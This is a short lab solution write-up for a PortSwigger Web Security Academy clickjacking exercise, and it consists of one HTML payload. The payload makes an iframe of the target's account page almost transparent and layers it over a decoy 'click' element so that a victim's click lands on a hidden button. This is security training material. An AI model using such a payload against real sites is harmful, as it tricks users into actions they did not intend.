<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected):<br>Basic clickjacking with CSRF token protection

</summary>

- Solution

    1. Payload
        ```html
        <style>
            iframe {
                position:relative;
                width:1000px;
                height:700px;
                opacity:0.0001;
                z-index: 2;
            }
            div {
                position:absolute;
                top:515px;
                left:60px;
                z-index: 1;
            }
        </style>
        <div>click</div>
        <iframe src="https://uuid.web-security-academy.net/my-account"></iframe>
        ```

</details>
